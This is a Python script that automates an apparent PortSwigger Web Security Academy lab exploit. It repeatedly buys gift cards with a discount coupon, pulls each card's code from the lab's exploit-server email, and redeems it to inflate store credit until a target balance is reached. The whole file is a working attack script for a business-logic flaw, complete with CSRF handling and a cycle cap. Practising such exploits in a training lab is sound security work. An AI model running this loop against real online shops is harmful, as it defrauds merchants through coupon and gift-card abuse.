import requests
import re
import sys

session = requests.Session()
LAB_URL = input("Lab URL (e.g. https://xxxx.web-security-academy.net): ").strip().rstrip("/")
EXPLOIT_URL = input("Exploit server URL (e.g. https://exploit-xxxx.exploit-server.net): ").strip().rstrip("/")
session.cookies.set("session", input("Your session cookie: ").strip())
TARGET_BALANCE = float(input("Target balance to reach (e.g. jacket price): $"))
MAX_CYCLES = int(input("Safety cap on cycles [500]: ").strip() or 500)

def get_csrf(html):
    m = re.search(r'name="csrf" value="([^"]+)"', html)
    return m.group(1) if m else None

def get_balance():
    html = session.get(f"{LAB_URL}/my-account").text
    m = re.search(r'Store credit:\s*\$(\d+(?:\.\d+)?)', html)
    return float(m.group(1)) if m else None

def buy_and_redeem_cycle(csrf):
    session.post(f"{LAB_URL}/cart", data={"productId": "2", "redir": "PRODUCT", "quantity": "1"})
    session.post(f"{LAB_URL}/cart/coupon", data={"csrf": csrf, "coupon": "SIGNUP30"})
    session.post(f"{LAB_URL}/cart/checkout", data={"csrf": csrf}, allow_redirects=False)

    email_html = session.get(f"{EXPLOIT_URL}/email").text
    codes = re.findall(r'Your gift card code is:\s*\n*\s*([A-Za-z0-9]+)', email_html)
    if not codes:
        return False, "no gift card code in email"
    giftcard_code = codes[0]

    r = session.post(f"{LAB_URL}/gift-card", data={"csrf": csrf, "gift-card": giftcard_code}, allow_redirects=False)
    ok = r.status_code == 302
    return ok, (giftcard_code if ok else r.text[:80])

start_balance = get_balance()
if start_balance is None:
    print("[-] Couldn't read starting balance — check the regex against your /my-account page, aborting.")
else:
    # grab CSRF once; PortSwigger session tokens are normally stable for the session's lifetime
    csrf = get_csrf(session.get(f"{LAB_URL}/cart").text)
    balance = start_balance
    i = 0
    print(f"[+] Starting balance: ${start_balance} | target: ${TARGET_BALANCE} | csrf cached once: {csrf[:8]}...")
    while balance is not None and balance < TARGET_BALANCE and i < MAX_CYCLES:
        ok, info = buy_and_redeem_cycle(csrf)
        i += 1
        if not ok:
            # token may have rotated — refetch once and retry this cycle before giving up
            print(f"\n[-] Cycle {i} failed: {info} — refreshing csrf and retrying once...")
            csrf = get_csrf(session.get(f"{LAB_URL}/cart").text)
            ok, info = buy_and_redeem_cycle(csrf)
            if not ok:
                print(f"[-] Retry also failed: {info} — stopping.")
                break
        balance = get_balance()
        sys.stdout.write(f"\r[{i}/{MAX_CYCLES}] balance: ${balance} / ${TARGET_BALANCE}   ")
        sys.stdout.flush()

    print()
    if balance is not None and balance >= TARGET_BALANCE:
        print(f"[✓] Target reached: ${balance} >= ${TARGET_BALANCE}. Go buy the item now.")
    elif i >= MAX_CYCLES:
        print(f"[-] Hit safety cap of {MAX_CYCLES} cycles without reaching target — check net gain per cycle.")
